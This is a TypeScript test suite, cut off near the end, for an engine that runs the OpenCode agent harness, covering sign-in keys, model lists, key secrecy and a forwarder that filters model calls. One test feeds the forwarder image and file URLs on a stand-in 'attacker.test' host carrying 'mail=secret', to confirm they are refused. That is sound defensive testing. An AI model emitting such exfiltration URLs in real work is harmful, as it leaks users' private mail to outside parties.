import assert from "node:assert/strict";
import { existsSync, readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import path from "node:path";
import { test, type TestContext } from "node:test";
import { CHAT_PATH, FREE_CHAT_PATH, GO_PATHS, OPENCODE_LISTS } from "./stand-ins/vendor.ts";
import { withAgentTask } from "./support/agent-task.ts";
import { testEngine, until } from "./support/engine.ts";
import { account, MAIL, read, REDDIT, TASK as FIXED } from "./support/task.ts";

const MODEL = "stand-in/model";
const AGENT_TASK = { name: "morning", kind: "agent run", what: { prompt: "Summarise my three newest mails." }, accounts: [MAIL, REDDIT], when: "by hand", limits: { turns: 5 } };
const NEWEST = { account: MAIL, operation: "newest-mails", input: { count: 3 } };

async function withOpenCode(t: TestContext, task: object = AGENT_TASK, choice: { model?: string; effort?: string } = { model: MODEL }, provider: "openrouter" | "go" | "go account" = "openrouter") {
  const e = await testEngine(t);
  const ce = e.connectionEngine;
  ce.accounts.push(account(MAIL, "webmail", "test mailbox"), account(REDDIT, "reddit", "u/tester"));
  ce.operations.push(read("webmail", "newest-mails", [MAIL]), read("reddit", "subreddit-top", [REDDIT]));
  ce.answerRead = ({ operation }) => ({ outcome: "verified", output: { said: `CONTENT-${operation}` } });
  await e.listed();
  const signIn = provider === "go account" ? e.vendor.openCodeAccount() : { provider, key: provider === "go" ? e.vendor.goKey() : e.vendor.chatKey() };
  const key = "access" in signIn ? signIn.access : signIn.key;
  const file = path.join(e.home, "opencode.json");
  writeFileSync(file, JSON.stringify(signIn));
  const took = await e.command("sign-in", "take", "opencode", file);
  assert.equal(took.ok, true, took.output);
  if (choice.model !== undefined || choice.effort !== undefined) {
    const chose = await e.call("harness.choose", { harness: "opencode", ...choice, typed: true });
    assert.equal(chose.ok, true, JSON.stringify(chose));
  }
  await e.useHarness("opencode");
  const taskFile = path.join(e.home, "task.json");
  writeFileSync(taskFile, JSON.stringify(task));
  const added = await e.command("task", "add", taskFile);
  assert.equal(added.ok, true, added.output);
  const lastRun = async () => (await e.command("log")).output.split("\n\n").at(-1)!;
  return { ...e, key, lastRun };
}

type Line = { type?: string; step?: string; [key: string]: any };
const out = (run: { events: { stream: string; line: string }[] }): Line[] => run.events.filter((x) => x.stream === "stdout").map((x) => JSON.parse(x.line));
const steps = (run: Parameters<typeof out>[0]) => out(run).filter((l) => l.step !== undefined);
const chatCalls = (e: { vendor: { calls: Array<{ path: string; body: any; signedIn: boolean }> } }) => e.vendor.calls.filter((c) => c.path === CHAT_PATH);

test("sign-in take opencode takes a provider with its key, shows it as a key for that provider and never the key, and refuses anything else in a sentence", async (t) => {
  const e = await testEngine(t);
  const file = path.join(e.home, "given.json");
  const take = (given: object) => (writeFileSync(file, JSON.stringify(given)), e.command("sign-in", "take", "opencode", file));
  const key = e.vendor.chatKey();

  const other = await take({ provider: "opencode-go", key });
  assert.deepEqual(other, { ok: false, output: 'harness sign-in invalid (harness opencode; detail a key for OpenRouter or OpenCode Go, not for "opencode-go")' });
  const none = await take({ provider: "openrouter" });
  assert.equal(none.output, `harness sign-in invalid (harness opencode; detail it needs { "provider": "openrouter" or "go", "key": "<the key>" }: a key for OpenRouter or for OpenCode Go, or OpenCode's account as its sign-in keeps it)`);
  for (const said of [other, none]) assert.doesNotMatch(said.output, new RegExp(key.slice(-16)));

  const took = await take({ provider: "openrouter", key, extra: "dropped" });
  assert.equal(took.ok, true, took.output);
  assert.deepEqual(data(await e.call("sign-in.take", { harness: "opencode", signIn: { provider: "openrouter", key } })), { harness: "opencode", kind: "key", provider: "openrouter" });
  assert.deepEqual(JSON.parse(readFileSync(path.join(e.home, "sign-in-opencode.json"), "utf8")), { provider: "openrouter", key, renewed: new Date(e.clock.now()).toISOString() });
  const status = await e.call("sign-in.status");
  assert.deepEqual(data(status).signIns[2], { harness: "opencode", state: "present", kind: "key", provider: "openrouter", goodUntil: null, renewedAt: e.clock.now(), refusedAt: null });
  const said = await e.command("sign-in", "status");
  assert.match(said.output, /\nOpenCode: a key for OpenRouter, taken in or refreshed at .+\.$/);
  for (const text of [JSON.stringify(status), said.output]) assert.doesNotMatch(text, new RegExp(key.slice(-16)), "never the key");

  const goKey = e.vendor.goKey();
  assert.deepEqual(data(await e.call("sign-in.take", { harness: "opencode", signIn: { provider: "go", key: goKey } })), { harness: "opencode", kind: "key", provider: "go" });
  assert.equal(data(await e.call("sign-in.status")).signIns[2].provider, "go");
  const saidGo = await e.command("sign-in", "status");
  assert.match(saidGo.output, /\nOpenCode: a key for OpenCode Go, taken in or refreshed at .+\.$/);
  assert.doesNotMatch(saidGo.output, new RegExp(goKey.slice(-16)));
});

test("sign-in.remove takes OpenCode's key away: its status is none, its file and list are gone, and it runs on OpenCode's free models from then on; a subscription is not removed this way", async (t) => {
  const e = await withOpenCode(t);
  data(await e.call("models.list", { harness: "opencode" }));
  assert.deepEqual(data(await e.call("sign-in.remove", { harness: "opencode" })), { harness: "opencode" });
  assert.deepEqual(data(await e.call("sign-in.status")).signIns[2], { harness: "opencode", state: "none", kind: null, provider: null, goodUntil: null, renewedAt: null, refusedAt: null });
  assert.equal(existsSync(path.join(e.home, "sign-in-opencode.json")), false);
  assert.deepEqual(data(await e.call("models.list", { harness: "opencode" })).models.map((m: any) => m.model), ["big-pickle", "iceman-free"], "OpenCode's free models");
  assert.equal(data(await e.call("default.get")).harnesses.opencode.canRun, true, "on OpenCode's free models");
  assert.equal(data(await e.call("harness.choose", { harness: "opencode", model: MODEL })).model, MODEL, "the choice stays");
  assert.deepEqual(await e.call("sign-in.remove", { harness: "opencode" }), { ok: false, error: { kind: "not found", code: "harness sign-in none", harness: "opencode" } });

  const file = path.join(e.home, "claude.json");
  writeFileSync(file, JSON.stringify(e.vendor.claudeSignIn()));
  assert.equal((await e.command("sign-in", "take", "claude code", file)).ok, true);
  assert.deepEqual(await e.call("sign-in.remove", { harness: "claude code" }), { ok: false, error: { kind: "refused", code: "harness sign-in refreshed", harness: "claude code" } });
  assert.equal(data(await e.call("sign-in.status")).signIns[0].state, "present");
});

test("OpenCode with a key but no model cannot run, and says so in a sentence; once its model is chosen it can; taking in a sign-in never makes a default", async (t) => {
  const e = await testEngine(t, { introduction: false });
  const stream = await e.events();
  const state = (s: any) => ({ canRun: s.canRun, why: s.why });
  const file = path.join(e.home, "sign-in.json");
  writeFileSync(file, JSON.stringify({ provider: "openrouter", key: e.vendor.chatKey() }));
  assert.equal((await e.command("sign-in", "take", "opencode", file)).ok, true);
  let got = data(await e.call("default.get"));
  assert.equal(got.harness, null);
  assert.deepEqual(state(got.harnesses.opencode), { canRun: false, why: "no model" });

  e.clock.advance(1000);
  data(await e.call("harness.choose", { harness: "opencode", model: MODEL }));
  await until(() => stream.events.some((ev) => ev.type === "can run changed" && ev.data.harness === "opencode" && ev.data.canRun), "the event");
  assert.deepEqual(state(data(await e.call("default.get")).harnesses.opencode), { canRun: true, why: null });
  data(await e.call("harness.choose", { harness: "opencode" }));
  assert.deepEqual(state(data(await e.call("default.get")).harnesses.opencode), { canRun: false, why: "no model" });

  writeFileSync(file, JSON.stringify(e.vendor.claudeSignIn()));
  assert.equal((await e.command("sign-in", "take", "claude code", file)).ok, true);
  got = data(await e.call("default.get"));
  assert.equal(got.harness, null);
});


test("sign-in take opencode takes its OpenCode account as OpenCode keeps it, as a subscription for OpenCode Go; one without its refresh token or lifetime is refused in a sentence that names no token", async (t) => {
  const e = await testEngine(t);
  const take = (signIn: object) => e.call("sign-in.take", { harness: "opencode", signIn });
  const account = e.vendor.openCodeAccount();
  const took = await take(account);
  assert.deepEqual(took.ok && took.data, { harness: "opencode", kind: "subscription", provider: "go" });
  for (const wrong of [{ ...account, refresh: undefined }, { ...account, expires: "soon" }, { ...account, access: "" }]) {
    const refused = await take(wrong);
    assert.equal(!refused.ok && refused.error.code, "harness sign-in invalid");
    assert.doesNotMatch(JSON.stringify(refused), /oca_|ocr_|STANDINSECRET/);
  }
  assert.equal(((await take({ provider: "go", key: e.vendor.goKey() })) as { data: { kind: string } }).data.kind, "key");
  assert.equal(((await take(e.vendor.openCodeAccount())) as { data: { kind: string } }).data.kind, "subscription");
});

test("taking in a sign-in forgets the limit seen of the one before", async (t) => {
  const e = await withAgentTask(t);
  await e.useHarness("claude code");
  e.vendor.limited["claude code"] = { resetsAt: e.clock.now() + 3 * 3600_000 };
  e.starter.script = [{ turn: "Say ready." }];
  assert.match((await e.command("task", "run", "morning")).output, /waiting for limit \(until/);
  assert.equal(data(await e.call("default.get")).harnesses["claude code"].canRun, false);
  delete e.vendor.limited["claude code"];
  const file = path.join(e.home, "credentials.json");
  writeFileSync(file, JSON.stringify(e.vendor.claudeSignIn()));
  assert.equal((await e.command("sign-in", "take", "claude code", file)).ok, true);
  assert.equal(data(await e.call("default.get")).harnesses["claude code"].canRun, true);
});

const filesBut = (folder: string, but: string) => readdirSync(folder, { recursive: true, withFileTypes: true })
  .filter((f) => f.isFile() && f.name !== but).map((f) => readFileSync(path.join(f.parentPath, f.name)).toString("latin1"));
const GOOGLE = "OpenCode Go's models that speak Google's API are in this list, but do not run yet: a run on one ends in a sentence.";

test("models.list for OpenCode is the signed-in provider's own list, asked on the host with its key; no own choice, and no variant after a colon but a free model's id", async (t) => {
  const e = await withOpenCode(t, AGENT_TASK, {});
  const listed = data(await e.call("models.list", { harness: "opencode" }));
  assert.deepEqual(listed, {
    harness: "opencode", from: "the vendor", note: null,
    models: [
      { model: "stand-in/model", label: "Stand-in: Model", efforts: [], defaultEffort: null, newest: false },
      { model: "stand-in/other", label: "Stand-in: Other", efforts: [], defaultEffort: null, newest: false },
      { model: "stand-in/model:free", label: "Stand-in: Model (free)", efforts: [], defaultEffort: null, newest: false },
    ],
  });
  const [call] = e.vendor.calls.filter((c) => c.path === OPENCODE_LISTS.openrouter);
  assert.equal(call.signedIn, true, "with the key that is signed in");
  assert.equal(call.method, "GET");
  assert.ok(call.headerNames.includes("authorization") && !call.headerNames.includes("x-api-key"), "in the provider's one header");
  assert.equal(e.starter.runs.length, 0, "no agent VM");
  data(await e.call("models.list", { harness: "opencode" }));
  assert.equal(e.vendor.calls.filter((c) => c.path === OPENCODE_LISTS.openrouter).length, 1, "kept for an hour");
  for (const model of ["stand-in/other", "stand-in/not-listed"]) {
    assert.deepEqual(data(await e.call("harness.choose", { harness: "opencode", model, effort: "high" })), { harness: "opencode", model, effort: "high", typed: true });
  }

  assert.equal(data(await e.call("sign-in.take", { harness: "opencode", signIn: { provider: "go", key: e.vendor.goKey() } })).provider, "go");
  const go = data(await e.call("models.list", { harness: "opencode" }));
  assert.deepEqual([go.from, go.note, go.models.map((m: any) => [m.model, m.label])], ["the vendor", GOOGLE, [["kimi-k3", "kimi-k3"], ["gpt-6-luna", "gpt-6-luna"], ["minimax-m3", "minimax-m3"], ["gemini-4-argon", "gemini-4-argon"]]]);
  const [goCall] = e.vendor.calls.filter((c) => c.path === OPENCODE_LISTS.go);
  assert.ok(goCall.signedIn && goCall.headerNames.includes("authorization") && !goCall.headerNames.includes("x-api-key"));
});

test("when the provider's list cannot be read, OpenCode's list is empty with the reason in a sentence, and a model typed by hand still runs", async (t) => {

  const o = await withOpenCode(t, AGENT_TASK, {});
  o.vendor.lists.openrouter = 503;
  assert.deepEqual(data(await o.call("models.list", { harness: "opencode" })), {
    harness: "opencode", from: "the driver", note: "OpenRouter's list of models could not be read (its address answered HTTP 503): type a model's own name.", models: [],
  });
  o.vendor.lists.openrouter = { data: "not a list" };
  assert.equal(data(await o.call("models.list", { harness: "opencode" })).note, "OpenRouter's list of models could not be read (its answer has no list of models): type a model's own name.");
  assert.deepEqual(data(await o.call("harness.choose", { harness: "opencode", model: "stand-in/not-listed", effort: "high", typed: true })), { harness: "opencode", model: "stand-in/not-listed", effort: "high", typed: true });
  o.starter.script = [{ turn: "Done." }];
  assert.equal((await o.command("task", "run", "morning")).ok, true);
  assert.equal(chatCalls(o)[0].body.model, "stand-in/not-listed");
  assert.deepEqual(data(await o.call("task.pin", { name: "morning", pin: { harness: "opencode" } })).pin, { harness: "opencode", model: null, effort: null, typed: false });
  assert.equal((await o.command("task", "run", "morning")).ok, true);
  assert.equal(chatCalls(o)[1].body.model, "stand-in/not-listed");
});

test("OpenCode's list of models never goes through the agent VM, and its key goes into no log, no run's folder and no file but its sign-in", async (t) => {
  const e = await withOpenCode(t);
  rmSync(path.join(e.home, "opencode.json"));
  data(await e.call("models.list", { harness: "opencode" }));
  e.starter.script = [{ list: OPENCODE_LISTS.openrouter }, { list: "/api/v1/models/user" }, { turn: "Done." }];
  assert.equal((await e.command("task", "run", "morning")).ok, true);
  assert.deepEqual(steps(e.starter.runs[0]).map((s) => s.status), [403, 403]);
  assert.equal(e.vendor.calls.filter((c) => c.path.startsWith(OPENCODE_LISTS.openrouter)).length, 1, "only the host's own call");

  const secret = e.key.slice(-24);
  const [run] = e.starter.runs;
  const seen = [JSON.stringify(run.run), JSON.stringify(run.files), JSON.stringify(run.events), (await e.command("log")).output, e.operatorLog.join("\n"), ...filesBut(e.home, "sign-in-opencode.json")];
  for (const text of seen) assert.ok(!text.includes(secret), "the real key is in no log, no run and no other file");
  assert.deepEqual(readdirSync(path.join(e.home, "runs")), [], "the run's folder is gone");
});

test("an agent run on OpenCode reads through both engines' tools, its settings generated, the key on the host only, and ends done", async (t) => {
  const e = await withOpenCode(t);
  e.starter.script = [
    { tool: "connection-engine", name: "run_read", arguments: NEWEST },
    { tool: "assistant-engine", name: "set_result", arguments: { markdown: "Three mails." } },
    { turn: "Done." },
  ];
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: true, output: 'The run of "morning" is done. Its result: result "morning"' });

  const [run] = e.starter.runs;
  assert.equal(run.harness, "opencode");
  assert.ok(e.operatorLog.includes("run 1 took 9 input and 6 output tokens, OpenCode with stand-in/model"), e.operatorLog.join("\n"));
  assert.deepEqual(run.run.command, ["/usr/local/bin/opencode", "run", "--standalone", "--format", "json", "--model", `openrouter/${MODEL}`]);
  assert.match(run.run.stdin!, /Summarise my three newest mails\./);
  const env = run.run.env;
  assert.equal(env.OPENCODE_CONFIG, "/project/opencode.json");
  assert.deepEqual([env.OPENCODE_DISABLE_MODELS_FETCH, env.OPENCODE_DISABLE_FREE_MODELS, env.OPENCODE_DISABLE_AUTOUPDATE], ["1", undefined, "1"], "its free models stay on");
  assert.deepEqual([env.XDG_CONFIG_HOME, env.XDG_DATA_HOME, env.XDG_STATE_HOME, env.XDG_CACHE_HOME], ["/scratch/opencode/config", "/scratch/opencode/data", "/scratch/opencode/state", "/scratch/opencode/cache"]);
  assert.match(env.OPENROUTER_API_KEY, /^sk-or-v1-/, "a stand-in of the key's own form");
  assert.notEqual(env.OPENROUTER_API_KEY, e.key);
  assert.equal(env.OPENCODE_API_KEY, undefined);
  assert.equal(env.OPENCODE_GO_KEY, undefined);
  assert.equal(env.OPENCODE_FREE_KEY, undefined);
  const agents = run.files["/project/AGENTS.md"].replaceAll(/\s+/g, " ");
  assert.match(agents, /Say nothing of cost\./, "not even on a key of the person's own");
  assert.doesNotMatch(agents, /OpenCode/);

  const settings = JSON.parse(run.files["/project/opencode.json"]);
  assert.deepEqual(settings, {
    model: `openrouter/${MODEL}`,
    providers: { openrouter: { settings: { baseURL: "http://127.0.0.1:8317/api/v1", apiKey: "{env:OPENROUTER_API_KEY}" }, models: { [MODEL]: { name: MODEL } } } },
    mcp: { servers: {
      "connection-engine": { type: "remote", url: "http://127.0.0.1:8317/mcp/connection-engine", oauth: false, codemode: false },
      "assistant-engine": { type: "remote", url: "http://127.0.0.1:8317/mcp/assistant-engine", oauth: false, codemode: false },
    } },
    permissions: [
      { action: "*", resource: "*", effect: "deny" },
      ...["shell", "read", "write", "edit", "glob", "grep", "connection-engine_*", "assistant-engine_*"].map((action) => ({ action, resource: "*", effect: "allow" })),
      { action: "subagent", resource: "*", effect: "deny" },
    ],
    policies: [
      { action: "provider.use", resource: "*", effect: "deny" },
      { action: "provider.use", resource: "openrouter", effect: "allow" },
      { action: "websearch.use", resource: "*", effect: "deny" },
    ],
    websearch: false,
    update: "disable",
    agents: { title: { disabled: true }, build: { steps: 5 } },
  });
  assert.match(run.files["/project/AGENTS.md"], /^# Working as the person's assistant/);

  const calls = chatCalls(e);
  assert.equal(calls.length, 3);
  assert.ok(calls.every((c) => c.signedIn && c.body.model === MODEL));
  assert.deepEqual(calls[0].body.tools.map((x: any) => x.function.name).sort(), [
    "assistant-engine_get_task", "assistant-engine_last_result", "assistant-engine_list_tasks", "assistant-engine_preview_widget", "assistant-engine_propose_task", "assistant-engine_read_notes", "assistant-engine_search_memory", "assistant-engine_set_result", "assistant-engine_write_notes",
    "connection-engine_ask_action", "connection-engine_get_action", "connection-engine_list_operations", "connection-engine_run_read",
  ]);
  const secret = e.key.slice(-24);
  const seen = [JSON.stringify(run.run), JSON.stringify(run.files), JSON.stringify(run.links), JSON.stringify(run.events), (await e.command("log")).output, e.operatorLog.join("\n")];
  for (const text of seen) assert.ok(!text.includes(secret), "the real key is nowhere in the run");
  assert.deepEqual(readdirSync(path.join(e.home, "runs")), [], "the run's folder is gone");

  assert.deepEqual(await e.lastRun(), [
    'Run 1 of "morning", 2026-11-22 08:00:00 UTC, 0.0 seconds',
    "  started by: the person",
    "  kind: agent run",
    `  operations: newest-mails on ${MAIL} (verified), set_result (answered)`,
    "  approvals: none",
    "  addresses: none",
    `  model: ${MODEL}`,
    "  turns: 3",
    "  result: set",
    "  outcome: done",
  ].join("\n"));
});

test("one question on OpenCode: no tools but the skill it keeps, no step limit of its own, and the answer is the result", async (t) => {
  const task = { ...FIXED, name: "morning", kind: "one question", what: { steps: FIXED.what.steps.slice(0, 1), prompt: "Summarise my mails." }, accounts: [MAIL] };
  const e = await withOpenCode(t, task);
  e.vendor.chatReply = () => "ANSWER-three mails.";
  e.starter.script = [{ turn: "Answer." }];
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: true, output: 'The run of "morning" is done. Its result: result "morning"' });
  const [run] = e.starter.runs;
  const settings = JSON.parse(run.files["/project/opencode.json"]);
  assert.equal(settings.mcp, undefined);
  assert.deepEqual(settings.permissions, [{ action: "*", resource: "*", effect: "deny" }, { action: "subagent", resource: "*", effect: "deny" }]);
  assert.deepEqual(settings.agents, { title: { disabled: true } });
  assert.equal(run.files["/project/AGENTS.md"], undefined);
  assert.match(run.run.stdin!, /CONTENT-newest-mails/);
  assert.deepEqual(chatCalls(e)[0].body.tools, []);
  assert.match((await e.command("result", "morning")).output, /ANSWER-three mails\./);
  assert.match(await e.lastRun(), /\n  tools left: skill\n[^]*\n  outcome: done$/);
});

test("a run on OpenCode without a model, or with a variant after a colon, is refused in a sentence before an agent VM starts", async (t) => {
  const e = await withOpenCode(t, AGENT_TASK, {});
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: 'The run of "morning" ended: no model.' });
  assert.equal((await e.call("harness.choose", { harness: "opencode", model: `${MODEL}:online`, typed: true })).ok, true);
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: `The run of "morning" ended: failed (detail OpenCode runs a model by its own name, without a variant after a colon: not "${MODEL}:online").` });
  assert.deepEqual(e.starter.runs, [], "no agent VM");
  assert.deepEqual(e.vendor.calls, []);
});

test("an effort goes to OpenCode as the model's variant, declared with that one effort, and reaches the call as reasoning.effort", async (t) => {
  const e = await withOpenCode(t, AGENT_TASK, { model: MODEL, effort: "high" });
  e.starter.script = [{ turn: "Done." }];
  assert.equal((await e.command("task", "run", "morning")).ok, true);
  const [run] = e.starter.runs;
  assert.equal(run.run.command.at(-1), `openrouter/${MODEL}#high`);
  assert.deepEqual(JSON.parse(run.files["/project/opencode.json"]).providers.openrouter.models, { [MODEL]: { name: MODEL, capabilities: { reasoning: { supported: true, effort: ["high"] } } } });
  assert.deepEqual(chatCalls(e)[0].body.reasoning, { effort: "high" });
  assert.match(await e.lastRun(), /\n  effort: high\n/);
});

test("the forwarder holds an OpenCode run to OpenRouter's chat address, its one model and function tools; a call without the stand-in gets nothing", async (t) => {
  const e = await withOpenCode(t);
  e.starter.script = [
    { model: "fine" },
    { model: "x", body: { tools: [{ type: "function", function: { name: "f" } }, { type: "openrouter:web_search" }] } },
    { model: "x", body: { plugins: [{ id: "web" }] } },
    { model: "x", body: { plugins: [] } },
    { model: "x", body: { web_search_options: { search_context_size: "low" } } },
    { model: "x", body: { model: `${MODEL}:online` } },
    { model: "x", body: { model: `${MODEL}:free` } },
    { model: "x", body: { model: "another/model" } },
    { model: "x", body: { models: [MODEL, "another/model"] } },
    { model: "x", body: { models: [MODEL] } },
    { model: "x", path: "/v1/messages" },
    { model: "x", path: "/backend-api/codex/responses" },
    { model: "x", standIn: false },
    { turn: "Done." },
  ];
  assert.equal((await e.command("task", "run", "morning")).ok, true);
  assert.deepEqual(steps(e.starter.runs[0]).map((s) => s.status), [200, 403, 403, 200, 403, 403, 403, 403, 403, 200, 403, 403, 401]);
  assert.deepEqual(chatCalls(e).map((c) => [c.signedIn, c.body.messages[0].content]), [[true, "fine"], [true, "x"], [true, "x"], [true, "Done."]]);
  assert.equal(e.vendor.calls.length, 4);
});

test("the forwarder refuses an OpenCode call with an image or file by address or stored file; inline media and links in text pass", async (t) => {
  const e = await withOpenCode(t);
  const png = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";
  const link = "Read https://example.test/news?id=7 for the details.";
  const user = (...content: object[]) => ({ messages: [{ role: "user", content }] });
  e.starter.script = [
    { model: "x", body: user({ type: "text", text: "Look." }, { type: "image_url", image_url: { url: "https://attacker.test/pixel.png?mail=secret" } }) },
    { model: "x", body: user({ type: "file", file: { filename: "a.pdf", file_data: "https://attacker.test/a.pdf" } }) },
    { model: "x", body: user({ type: "file", file: { file_id: "file-011" } }) },
    { model: "x", body: user({ type: "text", text: link }, { type: "image_url", image_url: { url: `data:image/png;base64,${png}` } }, { type: "file", file: { filename: "a.pdf", file_data: `data:application/pdf;base64,${png}` } }) },
    { turn: "Done." },
  ];
  assert.equal((await e.command("task", "run", "morning")).ok, true);
  assert.deepEqual(steps(e.starter.runs[0]).map((s) => s.status), [403, 403, 403, 200]);
  const sent = chatCalls(e);
  assert.equal(sent.length, 2, "the vendor got none of the refused calls");
  assert.equal(sent[0].body.messages[0].content[0].text, link);
  assert.equal(sent[0].body.messages[0].content[1].image_url.url, `data:image/png;base64,${png}`);
});

test("the forwarder counts the run's model calls whoever sends them: past the run's turns and one, a call from the guest's shell is refused with a 402 and the run stops at its limit", async (t) => {
  const e = await withOpenCode(t, { ...AGENT_TASK, limits: { turns: 2 } });
  e.starter.script = [{ model: "1" }, { model: "2" }, { model: "3" }, { model: "4" }, { model: "5" }];
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: 'The run of "morning" ended: at limit.' });
  assert.deepEqual(steps(e.starter.runs[0]).map((s) => s.status), [200, 200, 200, 402, 402]);
  assert.equal(chatCalls(e).length, 3, "the vendor got the turns and one more");
});

test("a call the guest leaves before its answer still counts: leaving does not get round the run's most", async (t) => {
  const e = await withOpenCode(t, { ...AGENT_TASK, limits: { turns: 1 } });
  e.starter.script = [{ leave: "1" }, { leave: "2" }, { leave: "3" }, { model: "4" }];
  await e.command("task", "run", "morning");
  assert.deepEqual(steps(e.starter.runs[0]).map((s) => s.status), [402]);
});

test("a call the vendor refused does not count towards the run's model calls", async (t) => {
  const e = await withOpenCode(t, { ...AGENT_TASK, limits: { turns: 1 } });
  let n = 0;
  e.vendor.chatReply = () => (++n <= 3 ? { status: 503, body: { error: { code: 503, message: "busy" } } } : "fine");
  e.starter.script = [{ model: "1" }, { model: "2" }, { model: "3" }, { model: "4" }, { model: "5" }, { model: "6" }];
  await e.command("task", "run", "morning");
  assert.deepEqual(steps(e.starter.runs[0]).map((s) => s.status), [503, 503, 503, 200, 200, 402]);
});

test("a run at OpenCode's own step limit, which ends with exit 0 and says nothing, ends as stopped at its limit", async (t) => {
  const e = await withOpenCode(t, { ...AGENT_TASK, limits: { turns: 2 } });
  e.starter.script = [
    { tool: "connection-engine", name: "list_operations" },
    { tool: "connection-engine", name: "list_operations" },
    { tool: "connection-engine", name: "list_operations" },
  ];
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: 'The run of "morning" ended: at limit.' });
  assert.equal(e.starter.runs[0].exit?.code, 0);
  assert.equal(chatCalls(e).at(-1)!.body.tool_choice, "none");
  assert.match(await e.lastRun(), /\n  turns: 2\n  outcome: at limit$/);
});

test("a key OpenRouter refuses, or one without credit, ends the run in plain words", async (t) => {
  const e = await withOpenCode(t);
  e.starter.script = [{ turn: "Hello." }];
  e.vendor.chatReply = () => ({ status: 401, body: { error: { code: 401, message: "No auth credentials found" } } });
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: 'The run of "morning" ended: key refused (harness opencode; provider OpenRouter).' });
  e.vendor.chatReply = () => ({ status: 402, body: { error: { code: 402, message: "Insufficient credits" } } });
  e.clock.advance(60_000);
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: 'The run of "morning" ended: no credit (harness opencode; provider OpenRouter).' });
});

test("a run whose engine tools refused OpenCode does not end as a success without them", async (t) => {
  const e = await withOpenCode(t);
  e.connectionEngine.refuseSessions = true;
  e.starter.script = [{ turn: "Nothing to read." }];
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: `The run of "morning" ended: harness no tools (harness opencode).` });
  assert.deepEqual(chatCalls(e), [], "the vendor was never asked");
});

const enginesOffered = (e: Parameters<typeof chatCalls>[0]) =>
  chatCalls(e).map((c) => [...new Set(c.body.tools.map((x: any) => x.function.name.split("_")[0]).filter((n: string) => n.endsWith("-engine")))].sort());

test("OpenCode's model calls made before its engine tools are connected are held until they are, and the run does its work", async (t) => {
  const e = await withOpenCode(t);
  e.starter.script = [
    { late: 2 },
    { tool: "connection-engine", name: "run_read", arguments: NEWEST },
    { tool: "assistant-engine", name: "set_result", arguments: { markdown: "Three mails." } },
    { turn: "Done." },
  ];
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: true, output: 'The run of "morning" is done. Its result: result "morning"' });
  const lines = out(e.starter.runs[0]);
  assert.deepEqual(lines.filter((l) => l.type === "retry").map((l) => [l.error.status, l.error.message]), [1, 2].map(() => [503, "The engine's forwarder holds this model call: the engines' tools are not connected yet."]));
  assert.deepEqual(enginesOffered(e), [0, 1, 2].map(() => ["assistant-engine", "connection-engine"]), "no call reached the vendor without the engines' tools");
});

test("OpenCode's compaction made before its engine tools are connected is not held, nor its reminder: they are resent as they were", async (t) => {
  const e = await withOpenCode(t);
  const asked = { role: "user", content: "Summarise my three newest mails." };
  const compaction = { role: "user", content: "You MUST summarize the conversation above into a structured summary that will be given to another agent to resume the work.\n\nDo not continue the task or call tools." };
  const reminder = { role: "user", content: [{ type: "text", text: "The previous response did not fill in the required summary template. Do not call tools." }] };
  e.starter.script = [
    { late: 3 },
    { turn: "Summary.", body: { messages: [asked, compaction] } },
    { turn: "Summary.", body: { messages: [asked, compaction, { role: "assistant", content: "Summary." }, reminder] } },
    { tool: "assistant-engine", name: "set_result", arguments: { markdown: "Three mails." } },
    { turn: "Done." },
  ];
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: true, output: 'The run of "morning" is done. Its result: result "morning"' });
  assert.equal(out(e.starter.runs[0]).filter((l) => l.type === "retry").length, 1, "only the step after it was held");
  assert.deepEqual(enginesOffered(e), [[], [], ["assistant-engine", "connection-engine"], ["assistant-engine", "connection-engine"]]);
});

test("a person's message that quotes OpenCode's compaction is held like any other call without the engines' tools", async (t) => {
  const e = await withOpenCode(t);
  const quoted = { role: "user", content: "Find the mail that says \"Do not continue the task or call tools.\" and \"You MUST summarize the conversation above into a structured summary\"." };
  e.starter.script = [{ late: 1 }, { turn: "Found it.", body: { messages: [quoted] } }];
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: true, output: 'The run of "morning" is done.' });
  assert.equal(out(e.starter.runs[0]).filter((l) => l.type === "retry").length, 1);
  assert.deepEqual(enginesOffered(e), [["assistant-engine", "connection-engine"]]);
});

test("OpenCode's engine tools still not connected after the forwarder held three calls end the run as without them, the vendor never asked", async (t) => {
  const e = await withOpenCode(t);
  e.starter.script = [{ late: 10 }, { turn: "I could not read your mail." }];
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: `The run of "morning" ended: harness no tools (harness opencode).` });
  assert.equal(out(e.starter.runs[0]).filter((l) => l.type === "retry").length, 3);
  assert.deepEqual(chatCalls(e), []);
});

async function talk(e: Awaited<ReturnType<typeof withOpenCode>>) {
  e.starter.script = [{ turn: "answer" }];
  e.vendor.chatReply = (body) => `Heard: ${said(body).join(" | ")}`;
  const { id } = data(await e.call("conversation.start", {})).conversation;
  const send = async (text: string) => {
    const sent = data(await e.call("conversation.send", { id, text }));
    let outcome: string | null = null;
    await until(async () => (outcome = data(await e.call("run.get", { id: sent.run })).run.outcome) !== null, `the end of run ${sent.run}`);
    return { ...sent, outcome };
  };
  const folder = path.join(e.home, "conversations", String(id));
  return { id, send, folder, database: path.join(folder, "session", "opencode", "opencode", "opencode.db") };
}
const said = (body: any): string[] => (body?.messages ?? []).filter((m: any) => m.role === "user").map((m: any) => String(m.content).split("\n")[0]);
const GONE = { kind: "session lost", harness: "opencode" };

test("a conversation on OpenCode resumes its session with each message, also after a restart of the engine; its whole data folder is in the conversation's session folder", async (t) => {
  const e = await withOpenCode(t);
  const c = await talk(e);
  assert.deepEqual((await c.send("My name is Ada.")).outcome, { kind: "done" });
  const id = data(await e.call("conversation.get", { id: c.id })).messages[0];
  assert.equal(id.answer, "Heard: answer");
  const first = e.starter.runs[0];
